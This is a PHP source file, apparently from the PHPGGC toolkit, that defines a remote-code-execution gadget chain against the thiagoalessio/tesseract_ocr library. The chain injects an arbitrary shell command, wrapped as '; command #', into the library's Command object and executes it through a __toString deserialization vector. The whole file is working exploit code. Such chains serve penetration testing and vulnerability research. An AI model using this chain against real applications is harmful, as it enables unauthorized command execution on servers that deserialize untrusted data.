<?php

namespace GadgetChain\TesseractOCR;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '2.3.0 <= 2.13.0+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'thiagoalessio/tesseract_ocr. POSIX shell only. The command output is not returned,
    and an exception is thrown after the command has run.';

    public function generate(array $parameters)
    {
        $inner = new \thiagoalessio\TesseractOCR\Command(['; ' . $parameters['command'] . ' #']);
        $ocr = new \thiagoalessio\TesseractOCR\TesseractOCR($inner);

        return new \thiagoalessio\TesseractOCR\Command([[$ocr, 'run']]);
    }
}
